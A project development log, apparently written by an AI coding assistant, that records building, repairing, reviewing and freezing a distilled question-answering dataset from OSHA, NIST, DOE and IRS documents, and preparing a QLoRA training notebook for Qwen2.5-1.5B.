- **Distillation:** a big model writes examples, a small one learns from them. The licence of the big one must
  allow it. Qwen2.5-7B is Apache 2.0, and the terms of OpenAI and Anthropic forbid it for competing models.
- **Data leakage:** if test text is also in the training data, the score is too good and means nothing.
- **Split by document and agency:** booklets of one agency repeat whole sentences. A random split of the
  questions would put the same sentence into training and test.
- **Hard negatives:** wrong passages about the same topic. With random ones, the model would only learn to
  pick the passage that mentions the topic at all.
- **4-bit loading:** the weights are stored with 4 instead of 16 bits, so a model with 7 billion weights
  fits on a free GPU.

**Decisions:**
- **Only the raw replies come from Colab.** `build` works everything else out again, so the same replies always
  give the same files. Rejected: building the dataset on Colab. There it could not use the code of the app.
- **The logic is in `teacher.py`, not in the notebook.** So tests, ruff and mypy cover it.
- **The teacher only writes the question for two facts.** The answer is put together from two checked facts.
  Rejected: letting it write the whole example, because then nothing proves the citations.
- **The teacher's prompts are in `finetune/teacher.py`** and not in `app/llm/prompts.py`. They never run in the app.
- **If one type has too few good examples, nothing is written.** `--allow-fewer` is a decision of a person.

**Commands:** see `finetune/README.md`. The tests: `cd backend && uv run pytest tests/test_make_dataset.py`

**Verified:**
- 31 new tests passed, ruff and mypy are clean. The teacher in the tests is a fake. The full test suite was not run.
- `prepare` ran with the eight real PDFs: 299 usable passages and no copied text.
- The chat format is equal to the official template of Qwen in all 897 compared examples. The longest one had
  3,407 tokens. It had real passages and a long placeholder answer.
- The notebook ran from start to end on the RTX 3050 with Qwen2.5-1.5B and 38 passages. Google Drive and the
  upload were stand-ins. All trial files are deleted.
- `evals/questions.json` is unchanged. No paid calls.

**Limitations:**
- The notebook has not run on Colab yet, and not with the 7B model. Its time there is unknown.
- **In the trial, only 4 facts passed all checks, and there was no usable hidden command.** We did not find out
  if the small model or the checks are the reason. The 7B model can have the same problem. Then `build` stops
  and lists the reasons.
- The teacher checks its own work, so it can miss its own mistakes. The review by a person is needed.
- The manifest proves what the files were made from. But a new run on Colab can give slightly different replies.
- The documents are in English and mostly about safety and IT. Other topics are not covered.

**Next steps:** run the notebook on Colab, then `build`, then read `review.md`. If more than 2 of the 40 training
examples are bad, change the prompt or a check, not single rows. Phase 7.2 starts after that.

**Interview Q&A:**
1. *How do you know that the generated answers are true?* Each one needs an exact quote. Code checks that the
   quote is in the cited passage and that all numbers match. Then the teacher and a person check it.
2. *Why not let GPT or Claude write the data?* Their terms forbid training competing models with their output.
   An open model with the Apache 2.0 licence has no such rule, and it is free.
3. *Why train with "unanswerable" questions?* Otherwise the model learns that there is always an answer, and
   makes one up. 20% of the training examples have `NO_ANSWER` as the right reply.

**Gotchas:**
- **The model did not keep to the JSON form.** It sent only the list, without `{"items": ...}`. On Colab, step 5
  would have stopped. Only the trial with a real model showed it: the fake teacher was too well behaved.
- **The message class of the app has had a field for images since Phase 6.** It would have been in each training
  line. A test that compares the whole message found it.
- **Qwen's default settings punish repeated words** (`repetition_penalty` 1.05). That is bad for exact quotes, so
  the notebook sets it to 1.0.
- **The zip contains a copy of `teacher.py`.** After a change there, run `prepare` again. Otherwise Colab uses the
  old file, and `build` says that replies are missing.

## 2026-12-17 — Phase 7.1: Repairing the dataset after the first Colab run

**Built:** The first run with Qwen2.5-7B gave only 163 of 270 training and 36 of 40 test examples. We found
the reasons in the saved replies and repaired the prompts, the checks and the selection. **The dataset still does
not exist.** It needs one more free run of the notebook, so 7.1 is not ticked in the progress list.

**Files:** changed: `finetune/teacher.py`, `finetune/make_dataset.py`, `finetune/generate_colab.ipynb`,
`finetune/README.md`, `backend/tests/test_make_dataset.py`. No file of the app was changed.

**Why examples were missing:**

| Reason | Proof in the replies | Repair |
|---|---|---|
| Too few facts | Training needs 337 different facts, and 213 were good | Up to three more rounds of new questions, only where facts are missing |
| The teacher copied the example of my prompt | "how long the permit is valid" was the answer for 111 of 281 pairs | Code joins two questions. The teacher only rewrites one of them |
| Wrong order of selection | Test had 10 candidates for `partly_answerable` and used none | `partly_answerable` chooses before `two_passages` |
| A good fact was thrown away because of another passage | 128 facts | The other passage is replaced by a spare one |
| Few hidden commands | 5 of 36. "Do not follow" was not in our list of verbs | Two new prompts, and more verbs in the list |

**Wrong examples were accepted too.** I read 36 test and 40 training examples. About 7 and 4 of them were bad, and our
limit is 2 of 40. So the checks are now stricter, for the old facts as well:
- **Minimum and maximum:** "not more than 4 feet" is no answer to "What is the minimum?".
- **Units:** the same number must have the same unit in the quote.
- **Worked examples:** numbers and people of a story ("Frankie's home") are not general rules.
- **Proof:** a third of the answer's important words must be in the quote itself.
- **Two new questions to the teacher:** is it a general fact, and is the question clear without the passage?

13 of the 331 accepted facts fail the new rules. 29 refused facts pass now, because the old rule was wrong, for
example for "text message" or "March 15,1991". They must still pass every check of the teacher.

**How it works:** Each reply is saved under the checksum of its request. The old prompts are unchanged, so the old
replies still fit. `prepare` puts them into the zip. The notebook only reads them, and writes new replies to
`teacher_raw_run2.jsonl`. `build` reads both files.

**Key concepts:**
- **Example leakage in prompts:** a model can copy the example instead of following it. A check must look for that.
- **Precision and recall of a check:** a strict rule loses good data, a weak one lets bad data in. We only found out
  which is which by reading real rejected and accepted items.
- **Content-addressed cache:** the key is made from the content. If a prompt changes, the old reply cannot be used by
  mistake.

**Decisions:**
- **Repair instead of `--allow-fewer`.** A smaller dataset would also have kept the wrong answers.
- **A used prompt is never edited.** A better one gets a new name. Otherwise all its saved replies would be lost.
- **New replies go into a new file.** Rejected: adding them to the old file, because a mistake could damage it.
- **Later rounds ask only the passages with the fewest facts**, two for each missing fact. That saves GPU time.

**Commands:** see `finetune/README.md`. The tests: `cd backend && uv run pytest tests/test_make_dataset.py`

**Verified:**
- 61 tests passed, ruff and mypy are clean. The full test suite was not run.
- All 1,700 old replies are in the zip. In the rehearsals, about 1,460 of them were used. The others belong to facts
  that are refused now, or to lists of passages that changed.
- The cells of the notebook ran with a stand-in for the model, Drive and the upload. The old zip was refused. The run
  was stopped after 900 answers and went on at the same place. The file of the first run did not change.
- The stand-in reached 268 of 270, 30 of 30 and 40 of 40, with no shared 8 words between the splits or with the
  evals. **These numbers only test the program. They do not say what the real teacher will do.**
- `teacher_raw.jsonl` and `evals/questions.json` have the same checksums as before. No paid calls, no GPU.

**Limitations:**
- The new prompts have not been tried with the real teacher. "Step 5" tries the two new checks on seven known
  questions first, and stops if they refuse good ones.
- The second run has more than twice as many requests as the first one, but most need only one word as an answer.
- Some rules are made for these documents. A circular answer such as "it should be checked before use" still gets
  through. So the review by a person is needed.

**Next steps:** run the notebook again, put `teacher_raw_run2.jsonl` next to the first file, run `build`, read
`review.md`. Phase 7.2 starts after that.

**Interview Q&A:**
1. *Your dataset was too small. Why not just loosen the checks?* We read the refused items first. Most were refused
   rightly. Only rules with a proven mistake were changed, and the accepted items showed that others had to be stricter.
2. *How did you reuse an expensive model run after changing the code?* The raw replies are saved, not the results. All
   checks run again on our computer, and only requests with a new text need the model.
3. *How do you find errors that all automatic checks miss?* Read samples of the accepted data too, not only the refused
   data. That is how we found the "$3,000 maximum", which was only a number from a worked example.

**Gotchas:**
- **A check can accept the mistake that it should find.** "How long the voltage protection is valid" has nearly all
  words of "What is the voltage protection?". Now the question word must be the same and no word may be new.
- **"Not more than" contains "more than".** So the maximum must be searched first.
- **A capital letter is not a name.** The first rule for invented people also found "Home" and "Community".

## 2026-12-18 — Phase 7.1: Two teacher checks failed their trial

**Built:** The second Colab run stopped at "Step 5", before the long work. The saved replies showed that both new
checks of the teacher were wrong. They got new prompts, and the trial now judges each check alone, in both
directions. **The dataset still does not exist.** It needs the run on Colab, so 7.1 is still not ticked.

**Files:** changed: `finetune/teacher.py`, `finetune/generate_colab.ipynb`, `finetune/README.md`,
`backend/tests/test_make_dataset.py`. No file of the app was changed.

**What the 14 replies showed:**

| Check | Reply of the teacher | Fault |
|---|---|---|
| "Is it a general fact?" (`CHECK_GENERAL`) | `FACT` for 7 of 7, also for "Frankie's home" and "Jay's business use" | It found no story at all |
| "Is the question clear alone?" (`CHECK_ALONE`) | `UNCLEAR` for 5 of 7, also for "How far apart must the rungs of a portable ladder be spaced?" | It refused 2 of 4 good questions |

The trial only stopped because of the second fault. The first one was hidden: the three bad questions were
refused, but by the wrong check.

**Why the prompts failed:**
- **The label had a second meaning.** "$9,200" in Frankie's story is "a fact" too, so `FACT` fitted to everything.
- **The rule had no edge.** "Something that is not explained" fits to every subject. No question explains what a
  ladder is.

**How it works now:**
- `CHECK_EXAMPLE` gets the passage, the question, the answer and the quote. It replies `RULE` or `EXAMPLE`. It says
  what an example is: one person or business with its own amounts. It has one short illustration.
- `CHECK_POINTING` gets the title and the question. It replies `YES` only for three named faults: the person of an
  example, a word such as "that case" for something that is never named, or "the step" without saying which one.
  It says that a technical word is fine, and it has ten short examples.
- The trial has 16 good questions from all documents, 7 stories and 5 questions that name an invented person. All
  are real facts of the first run that I read. Each check may be wrong twice in a group. So a check that always
  says the same word fails, which the old trial did not notice.
- The examples inside the prompts are invented and are not questions of the trial. Otherwise the trial would only
  test if the teacher can copy.

**Key concepts:**
- **Label leakage:** a model also reads the label as a normal word. A label must not fit to both classes.
- **Operational definition:** "unclear" is an opinion. "Uses 'that case' and never names it" can be checked.
- **Few-shot prompt:** some solved examples in the prompt. A small model follows examples better than a definition.
- **False refusals and misses:** a check has two ways to be wrong. With only one of them measured, a check that
  refuses everything, or nothing, looks good.
- **Base rate:** of 445 facts that pass our rules, I found one or two unclear questions. So even a check that is
  wrong for 1 good question in 10 would throw away far more good facts than bad ones.

**Decisions:**
- **New prompts with new names, not edited ones.** `CHECK_GENERAL` and `CHECK_ALONE` stay in the file, and a test
  holds their checksums. So their 14 replies still fit, and no old reply can answer a new prompt.
- **The trial was made stricter, not looser.** Rejected: raising the limit from 1 refused question to 2 with the
  old prompts. The run would have gone on with one check that refuses half of the good facts and one that does nothing.
- **Rejected: removing the two checks.** Our rules miss "irs587-032#1": its story about Guadalupe starts one
  passage earlier. Only the teacher can see that. It is now one of the 7 stories of the trial.
- **Rejected: trying prompts on my own computer.** It needs the 15 GB model and the GPU. The trial on Colab is
  only 46 short requests, and tells the same.
- **The answers go on in `teacher_raw_run2.jsonl`.** The input file has version 3, so the notebook asks for the
  new zip once. If the file in Drive is gone, the copy from the zip is used.

**Commands:** `cd backend && uv run pytest tests/test_make_dataset.py`. Colab: see `finetune/README.md`.

**Verified:**
- 68 tests passed, ruff and mypy are clean. The full test suite was not run.
- The cells of the notebook ran with a stand-in for the model, Drive and the upload. Both old zips were refused.
  1700 and 14 saved answers were found, and none was asked again. The run was stopped after 900 answers and went
  on at the same place. With the Drive file deleted, all 14 old answers came back from the zip.
- A stand-in that always says `RULE` stopped the trial: "misses bad ones: 7 of 7".
- `teacher_raw.jsonl`, `teacher_raw_run2.jsonl` and `evals/questions.json` have the same checksums as before.
  The first try is also saved in `documind-backups/finetune-run2-try1`. No paid calls, no GPU, no downloads.

**Limitations:**
- **The two new prompts have not been tried with the real teacher.** They can fail the trial again. Then the
  printed lines show which questions, and the prompt is improved again, not the limit.
- The trial knows only one kind of unclear question: a named person. Other kinds are too rare in our data to test.
- The stand-in reached 24 of 27 for `partly_answerable` in training, because it cannot rewrite questions. As in
  the last entry, these numbers only test the program.

**Interview Q&A:**
1. *Your LLM check passed your test set, and it was still broken. How?* The test only counted refused good items.
   A check that accepts everything passes that. Now both kinds of mistake are counted for each check alone.
2. *How do you make a small model a reliable judge?* Ask for something that can be observed, give labels that fit
   to one class only, show a few solved examples, and measure it on items that a person has labelled.
3. *Why did you keep the prompts that failed?* The replies are saved under the checksum of the request. If the old
   text is gone, nobody can tell later what those replies answered.

**Gotchas:**
- **The copy of the input file in Drive was reused.** The notebook keeps the zip under its version number. Without
  a new number, it would have run the old code again.
- **A test found a mistake in an error message.** "An old teacher.py is loaded" looked like the use of
  `teacher.py` as code, and the notebook test checks every `teacher.` name. The message has other words now.
- **`pytest` printed nothing.** The first start after a change took longer than my time limit. It was no endless
  loop: the same tests take 6 seconds.

## 2026-12-18 — Phase 7.1: Worked examples are found by Python, not by the teacher

**Built:** The third try on Colab stopped at "Step 5" again: the teacher found only 2 of 7 known worked examples.
Now a rule in Python finds the passages with a worked example, and the teacher is not asked about them any more.
A person looks at the cases that Python cannot decide. **The dataset still does not exist**, so 7.1 is not ticked.

**Files:** changed: `finetune/teacher.py`, `finetune/make_dataset.py`, `finetune/generate_colab.ipynb`,
`finetune/README.md`, `backend/tests/test_make_dataset.py`. No file of the app was changed.

**The result of the third try** (reported from Colab; I did not see these replies myself):

| Check of the teacher | Good questions accepted | Bad questions found | Limit |
|---|---|---|---|
| "Is it a rule or a worked example?" | 16 of 16 | 2 of 7 | failed: 5 missed, 2 are allowed |
| "Is the question clear alone?" | 16 of 16 | 3 of 5 | passed |

**What the sources showed:**
- Worked examples are only in the tax guide, and that is the whole test split. The other seven documents have no
  "Example." and no invented person, in any chunk.
- 17 of the 52 passages of the tax guide have a worked example. All 7 known wrong facts come from them.
- Chunks overlap: a chunk starts with the last sentences of the chunk before. So a story can leak into the next one.
- One chunk is mostly a table, so it is no passage of ours. But an example starts in it and goes on in the next
  passage, with "you" and "$3,000", without a name. No rule can see that.

**How it works:**
1. **Rule, in `prepare`:** a passage has a story if it has "Example." or the name of an invented person. The names
   are collected from all chunks of the document. So "Guadalupe decided" is found, although the verb that shows
   that Guadalupe is a person stands one chunk earlier.
2. **A story passage gives no facts** and is not asked for questions. It can still be a wrong passage in an
   example, so the saved replies about wrong passages still fit.
3. **Source context:** the passage after a story chunk gets the text of that chunk. A quote from the sentences
   that both share is refused.
4. **Teacher:** the support check, the check for a clear question and the checks of the other passages stay.
5. **Person:** in `review.md`, every example from one of the 8 passages after a story has a line "Look closely",
   with the end of the story before it.

**Key concepts:**
- **Recall:** the share of bad items that a check finds. 2 of 7 is 29%, so 5 of 7 stories would have got through.
- **Hybrid validation:** rules for what can be defined exactly, a model for meaning, a person for the rest. Each
  one does what it is reliable for.
- **Document-level context:** a chunk alone does not show everything. Names and stories come from its neighbours.
- **Chunk overlap:** chunks share some sentences, so that no sentence loses its context. Here it also carries the
  end of a story into the next chunk.
- **Trading recall for precision:** the rule drops whole passages. It loses good facts to be sure about the bad ones.

**Decisions:**
- **The teacher's example check is retired, and its limit was not raised.** Two prompts found 0 of 3 and 2 of 7.
  A check with such a result gives a feeling of safety and no safety.
- **Whole passages are left out, not only the text after "Example."** Rejected: the finer rule keeps about 4 more
  facts, but Python cannot see where an example ends.
- **The 8 passages after a story stay, with a mark for the review.** Rejected: leaving them out too. Then 27
  passages with 37 good facts are left, and the test split needs 50.
- **The trial keeps the limit for the other check.** 3 of 5 passed by the limit that was set before the run. The
  two misses name a person, and our rules refuse such questions anyway.

**Commands:** `cd backend && uv run pytest tests/test_make_dataset.py`. Colab: see `finetune/README.md`.

**Verified:**
- 74 tests passed, ruff and mypy are clean. The full test suite was not run.
- Tests with shortened real text of the tax guide: all 7 known stories are left out. Normal passages, "a few
  examples" and "Even then" are not taken for stories.
- On the real input: 17 passages are marked, all in the test split, and 8 follow one. Training and validation
  are unchanged: all other fields of all 299 passages, the pairs and the goals are equal to version 3.
- The cells of the notebook ran with a stand-in for the model, Drive and the upload. All three old zips were
  refused. 1700 and 58 saved answers were found. The trial needed no new answer. A stop after 900 answers went on
  at the same place. No retired prompt was asked.
- `teacher_raw.jsonl`, `teacher_raw_run2.jsonl` and `evals/questions.json` have the same checksums as before.
  Version 3 is also saved in `documind-backups/finetune-run2-try2`. No paid calls, no GPU, no downloads.

**Capacity of the test split:**
- It needs 50 different facts. The goal is 60, with some to spare.
- Round 1 gives 49 facts that pass the rules and the support check: 16 are lost with the story passages, and 1
  by the shared sentences. About 15 of these 17 were real rules.
- With the saved replies about the other passages, 42 are left after round 1, if the check for a clear question
  refuses none. So the later rounds must bring at least 8 more from 35 passages. **This is not sure before the run.**
- If the test split stays too small, `build` stops and says so. No check is loosened for it.

**Limitations:**
- A worked example without a name and without "Example.", in a passage that follows no story chunk, is not found.
  The review by a person is the last check for it.
- The rule knows the words of this tax guide. Another document may write "For instance," or "Case study".
- The stand-in reached 2 of 4 for `partly_answerable` in the test split, because it cannot rewrite questions.
  This number only tests the program, but the real teacher has not tried that prompt either.

**Interview Q&A:**
1. *Your LLM judge had poor recall. What did you do?* I measured it on labelled cases, and did not trust it. The
   class could be defined in code, so a rule replaced the judge. The judge stays only where it passed its test.
2. *Why did the rule need the whole document?* The chunk with the wrong fact had no "Example." and no verb next
   to the name. Both were in the chunk before. Only the names of the whole document made it visible.
3. *What does the rule cost?* 17 good-looking facts of the test split, of which about 15 were real rules. I
   accepted that, because a wrong answer in the test set makes every later measurement wrong.

**Gotchas:**
- **A heading at the very end of a chunk.** One chunk ends with "Example." and nothing after it. The rule needs a
  space after the word, so this chunk is not a story. The next chunk has the example and is marked.
- **"Even then" looked like a person**, because "then" is one of the verbs of the rule. In the whole document,
  "even" is also a normal word, so it is no name.
- **My test text had no "even".** So the test found "Even" as a name. I added a real sentence of the guide with
  that word.
- **A rehearsal number was wrong in my notebook text.** I wrote 60 saved answers. The trial of the third try
  asked 44 questions and not 46, so 58 are saved.

## 2026-12-18 — Phase 7.1: Final review, with a list of refused examples

**Built:** The first dataset had 270/30/40 examples, but the review found too many bad ones. Now two more checks
run in `build`, and a file lists what the review refused. All 340 examples of the final dataset were read against
their five passages. No Colab run was needed. **7.1 is not ticked: it waits for the final approval.**

**Files:** new: `finetune/excluded.json`. Changed: `finetune/make_dataset.py`, `finetune/README.md`,
`backend/tests/test_make_dataset.py`. Not changed: `finetune/teacher.py`, the notebook, `jobs.json`,
`colab_input.zip`, both `teacher_raw` files, `evals/questions.json`, `PLAN.md` and every file of the app.

**Why the first dataset failed:** the review of all 40 test examples and 40 training examples found 5 wrong and
5 unclear examples. 3 of the 40 training examples were bad, and the limit was 2. So single repairs were not allowed.

| Fault | Example | What stops it now |
|---|---|---|
| The chunk ends in the middle of a sentence or a list | A list of 4 items, of which the passage shows 2 | Check: the quote touches the end of the passage |
| A row of a table is read as a sentence | "... are tracked Medium" | Check: the quote ends with Low, Medium or High |
| NO_ANSWER, but another of the five passages answers | Question about Preparation, answer in passage 2 | The review, and a line in `excluded.json` |
| The question or the answer says more than the passage | "must" for "should", "single filer" | The review, and a line in `excluded.json` |

**How it works:**
1. `teacher.generate` builds a fixed pool from the saved replies: 2,840 drafts from 759 facts. `select` only
   chooses 340 of them, always in the same order.
2. The two new checks and the list act in `select`. So no question to the teacher changes, and the saved replies
   still answer all 6,135 requests. A check in `teacher.py` would change which passages are asked again in rounds
   2 to 4, and those replies do not exist.
3. A refused fact is skipped, and the next draft in the order takes its place.
4. `excluded.json` is `{"id": "reason"}`. The id of a fact refuses every example with that fact. The id of one
   example refuses only this example, and the fact can be used in another type.
5. `manifest.json` records the checksum of `excluded.json`.
6. After each build, a script in the scratch folder compared the new dataset with what was read before, by a
   checksum of question, answer and passages. Only new or changed examples were read again.

**The review, round by round:**

| Round | Examples read | Not accepted | Then |
|---|---|---|---|
| 1 (the old sheet) | 80 | 16 facts | 13 into the list, 3 are caught by the two checks |
| 2 (all others of the new dataset) | 293 | 34: 4 test, 30 training, 0 validation | Build: test `single` 19 of 20 |
| 3 | 57 | 4 | Build: test `single` 19 of 20 again |
| 4 | 7 | 2 | One of the two was the first choice for the role change, see Decisions |
| 5 | 3 | 1 | |
| 6 | 2 | 0 | Nothing unread is left |

**Final result:**
- 270 training, 30 validation and 40 test examples. Every type has its quota: 135/40/27/54/14, 15/4/3/6/2 and
  20/6/4/8/2 (`single`, `two_passages`, `partly_answerable`, `unanswerable`, `injection`).
- Training: only OSHA and NIST (270). Validation: only DOE (30). Test: only IRS (40). No fact is used twice.
- Longest example: 3,307 of 4,096 tokens.
- The two checks refuse 57 + 4 facts of the pool: 46 + 4 in training, 6 in the test split, 5 in validation.
- `excluded.json` has 54 lines: 48 facts and 6 single examples. 12 are from the test split, 42 from training,
  none from validation.

| Reason in `excluded.json` | Lines |
|---|---|
| The question or the answer does not match the passage | 30 |
| A refusal is wrong or garbled (NO_ANSWER, or the missing half of `partly_answerable`) | 17 |
| A row of a table, with a question that only repeats it | 4 |
| The sentence is cut at the start of the chunk | 2 |
| No fault: role change for the test split | 1 |

**Kept, although the question is loosely worded** (the answer is right and the passage says it; look at these first):
`irs587-059#1:single`, `nist800-61r3-019#1:single`, `nist800-61r3-019#3:single`, `osha3088-009#7:single`,
`nist800-61r3-064#6:single`, `osha3080-007#8:single`, `nist800-124r2-020#1:single`, `osha3088-014#6:single`,
`osha3088-009#6:single`, `nist800-61r3-033#6:single`, `osha3124-006#8:single`, `nist800-124r2-028#6:single`,
`nist800-124r2-015#9:single`, `osha3088-008#6+osha3088-012#3:two`, `osha3088-017#6+osha3088-016#7:two`,
`nist800-61r3-031#8+nist800-61r3-039#9:partly`, `osha3124-015#8+osha3124-004#1:partly`,
`nist800-124r2-062#3:unanswerable`, `nist800-124r2-038#6:unanswerable`.

**Key concepts:**
- **Deterministic replay:** every reply is saved under the checksum of its request. The build asks the same
  requests again and reads the answers from the file. So a build needs no GPU and always gives the same result.
- **Candidate pool and selection:** generating is expensive, choosing is cheap. With more drafts than needed, a
  bad example is replaced by choosing again, not by generating again.
- **Exclusion list (denylist):** the review does not edit data. It writes an id and a reason into a file, and the
  program does the rest. So every decision of a person can be read, undone and checked.
- **False refusal:** NO_ANSWER is only right if none of the five passages answers. This depends on the
  neighbours, not on the fact. That is why an example can be refused without its fact.
- **Label noise:** a wrong answer in the training data teaches the mistake. In the test data it makes every
  later measurement wrong. So an unclear example is replaced, not kept.
- **Greedy selection:** the program fills one type after the other and never goes back. It is simple and
  repeatable, but it can miss a solution that a different order would find.

**Decisions:**
- **Checks in `select`, not in `teacher.py`.** Rejected: the cleaner place is next to the other fact checks. But
  then rounds 2 to 4 ask about other passages, replies are missing, and Colab must run again.
- **Read everything, not a new sample of 40.** Rejected: a new sample. Round 2 found 34 bad examples in 293
  (12%). A sample of 40 would have failed again, and a pass would have left about 30 bad examples in the data.
- **Never edit an answer.** Rejected: repairing a question by hand is faster. But then the answers are partly
  mine, and the plan says that neither OpenAI nor Claude writes training answers. Refused examples are replaced.
- **Ids of single examples in the list** (not in the first plan). First all faults were listed as facts. Then the
  test split had 19 of 20 `single` examples. Two of its faults did not belong to the fact: one false NO_ANSWER
  and one garbled sentence for the missing half. Listing only these two examples gave the facts back.
  Rejected: stopping at 39 test examples, although no check had to be loosened.
- **One role change in the test split.** After round 3 the test split had 19 `single` again, and no spare was
  left: the others are refused, cut by a check, too similar to another question, or their passage already gives
  2 answers. But a passage may still give a NO_ANSWER example. So one good NO_ANSWER example is listed
  (`irs587-025#9:unanswerable`). Its fact became the 20th `single`, and another fact took the NO_ANSWER place.
  Three new examples came in, all were read, and training and validation stayed the same. No check and no quota
  changed. Rejected: 3 answers per passage (loosens a rule and mixes all splits again), and another Colab run.
  The first choice for the change (`irs587-041#6`) gave a muddled question as `single`, so I took another fact.
  To undo it, delete that line: `build` then stops with "test single 19 of 20".
- **No fact rule for "the passage starts in the middle of a sentence".** It found 1 fact in the trial. The review
  found 2 such cases, and they are in the list.

**Commands:**
```
uv --directory backend run --with tokenizers==0.21.4 python ../finetune/make_dataset.py build
cd backend && uv run pytest tests/test_make_dataset.py
```

**Verified:**
- 89 tests passed (15 new for this step). ruff, ruff format and mypy are clean. The full test suite was not run.
- `teacher_raw.jsonl` (`13c2bcc9...`), `teacher_raw_run2.jsonl` (`3636e031...`) and `evals/questions.json`
  (`e8ac70d4...`) have the same checksums as before. The build used both reply files and missed no reply.
- The manifest has the checksum of `excluded.json` (`4f3226e2...`) and counts 54 listed lines.
- The first dataset, the review notes and the checksums of what was read are saved in `documind-backups`.
- No Colab run, no GPU, no download, no paid call. No file of the app was changed.

**Limitations:**
- A model did this review, not a person. The last check is yours: `review.md` and `excluded.json`.
- "Unclear" is a judgement. I refused an example when the answer said more or less than the passage, and kept
  it when only the question was loosely worded. The 19 examples above are the borderline of that rule.
- The test split has no spare `single` left. One more refused test fact means 39 test examples, a rule change,
  or a new Colab run.
- The injected commands are given by position. When an example was replaced, 9 other injection examples got
  another command. They were read again.

**Interview Q&A:**
1. *Your quality gate failed. Why did you not fix the bad rows?* The gate was a sample: 3 bad in 40 means about
   20 bad in 270. Fixing the 3 that I saw leaves the others. So I fixed the causes with two rules, and then read
   everything once.
2. *How did you replace 50 examples without generating again?* The teacher had written 2,840 drafts, and the
   dataset needs 340. All replies are saved under the checksum of their request, so the build repeats exactly.
   A refused id is skipped and the next draft is taken.
3. *Why can a fact be good and its example bad?* For NO_ANSWER the fact is removed, and four other passages are
   shown. If one of them answers the question, the label is wrong, but the fact is still a good `single`
   example. So the list knows two kinds of ids.

**Gotchas:**
- **"The build gives the same result as the first run."** It did not. The build used version 4 and both reply
  files, and the result was 270/30/40. The first refused line, "163 teacher: answer is not fully supported", has
  the same number as the 163 training examples of the first run. That was chance.
- **The new end-of-passage check refused my test data.** The invented passages had three short sentences, so the
  last ones were always "at the end". Every invented passage got a closing line of six words.
- **Listing facts for example faults emptied the test split.** Each listed fact is lost for all five types. Ids
  of examples fixed it.
- **A test that passed by luck.** My first test for example ids hoped that a freed fact is chosen again. In the
  invented data it was not. The test now fills one type completely, so the result does not depend on the order.
- **Review by id is not enough.** An example kept its id but got another hidden command. Comparing a checksum of
  the content found 9 such examples.
- **`python - <<EOF` hangs in Git Bash on this computer.** A bare `python` opens a stub of VS Code. Use
  `uv run python`.

## 2026-12-18 — Phase 7.1: Dataset approved and frozen

**Built:** The dataset was approved, with the ids of single examples in `excluded.json` and the one role change
in the test split. It is frozen now: its checksums are in Git, and a full copy is outside the repository.
Phase 7.1 is ticked in the list at the top. Nothing was generated again and no check was changed.

**Files:** new: `finetune/dataset.sha256`. Changed: `finetune/README.md` (section "The dataset is frozen"),
`NOTES.md`. Copy: `documind-backups/finetune-7.1-final` (dataset, manifest, review sheet, both reply files,
`jobs.json`, the zip for Colab, the tokenizer, the code and its own `SHA256SUMS`).

**How it works:** `finetune/outputs/` is not in Git, because the files are large and can be built again. So Git
keeps only their checksums. Before training, `sha256sum -c` shows if the files are still the approved ones.

| File | SHA-256 (first 16 characters) |
|---|---|
| `train.jsonl` (270 lines) | `b07ff6e206ea93f9` |
| `validation.jsonl` (30 lines) | `f2939514189b293e` |
| `test.jsonl` (40 lines) | `bca5cde1e8b97337` |
| `manifest.json` | `06d27578c9ee3de1` |
| `teacher_raw.jsonl` (run 1, never changed) | `13c2bcc9cbd97062` |
| `teacher_raw_run2.jsonl` | `3636e0319251cfab` |
| `jobs.json` | `c82eda36340f0485` |
| `finetune/excluded.json` | `4f3226e2f75892f4` |
| `evals/questions.json` (Phase 4, not touched) | `e8ac70d4a535f5ce` |

**Key concepts:**
- **Dataset freeze:** after the approval the data may not change, because every later number (loss, test
  results) belongs to exactly this version. A change makes a new version with a new name.
- **Checksum as identity:** two files with the same SHA-256 are the same file. So a short text file in Git can
  pin large files that are not in Git.
- **Provenance:** the manifest says which sources, prompt, models and replies made the dataset. With the
  checksums, a result can be traced back to its data.

**Decisions:** checksums in Git and the data outside. Rejected: the dataset in Git (5 MB of JSON lines that
change as a whole, and the public repository would hold a second copy of the source texts). Rejected:
read-only files. `build` gives the same bytes again, and a write error would only hide that.

**Commands:**
```
cd finetune/outputs && sha256sum -c ../dataset.sha256
cd backend && uv run pytest tests/test_make_dataset.py
```

**Verified:** all 7 lines of `dataset.sha256` say OK. The checksums of the three dataset files and of all inputs
are equal to those in `manifest.json`. All 17 files of the copy are equal to their `SHA256SUMS`. 89 tests
passed. `build` was not run again.

**Interview Q&A:**
1. *Why freeze a dataset?* A model and its test numbers are only comparable if the data is the same. Without a
   freeze, nobody can say later which data a result came from.
2. *How do you version data that is not in Git?* With a manifest and checksums in Git, and the files in a copy
   or an object store. Tools like DVC do the same with more comfort.
3. *What do you do if a bad example is found after the freeze?* I do not change the frozen files. I add the id to
   the list, build a new version, write new checksums and train again. Old results keep their old version.

**Gotchas:** none in this step.

## 2026-12-18 — Phase 7.2: Training notebook and comparison, ready for the Colab run

**Built:** The notebook that trains Qwen2.5-1.5B-Instruct with QLoRA on a free T4, and compares the model
before and after training on the 40 test questions. All settings and rules are in a Python file without a GPU
library, so they have tests. **Nothing was trained yet, and nothing was uploaded. 7.2 is not ticked: it waits
for the Colab run and the review of the answers.**

**Files:** new: `finetune/training.py`, `finetune/train_colab.ipynb`, `backend/tests/test_training.py`.
Changed: `finetune/README.md`, `backend/pyproject.toml` (the new file is type-checked), `NOTES.md`.
Not changed: the dataset, `make_dataset.py`, `teacher.py`, `excluded.json`, `dataset.sha256`, every file of
the app, `evals/`, `PLAN.md`.

**How it works:**
1. `training.py pack` checks the three dataset files against `dataset.sha256` and writes
   `train_input.zip`: the dataset, the checksums and `training.py` itself.
2. The notebook unpacks it, checks the checksums again, and loads the model in 4-bit with Unsloth.
3. It checks the tokenizer: the chat format must be equal letter by letter, and the token counts must be the
   ones of the dataset (728,681 for training, longest text 3,307).
4. It adds the LoRA weights. They start at zero, so the model still answers like the untrained one. This
   model answers the 40 test questions. Every answer is saved in Drive at once.
5. It builds the trainer and hides everything before the answer from the loss. Then it checks all 300 texts:
   the prompt has the label -100, and what is left is exactly the answer and its end sign.
6. It trains 2 epochs. After each epoch it measures the loss on the 30 validation texts and saves a
   checkpoint. The epoch with the lower validation loss wins.
7. The chosen model answers the same 40 texts with the same function. `training.py` marks both answers and
   applies the rule. The report is downloaded.
8. Only if the rule is passed: the weights are merged and written as GGUF, Q8_0 and Q4_K_M.
9. The last cell uploads to a private Hugging Face repository, but only after `UPLOAD = False` is changed.
10. `training.py report` writes `comparison.md` (both answers side by side with the passages) and the
    numbers into `evals/results/`.

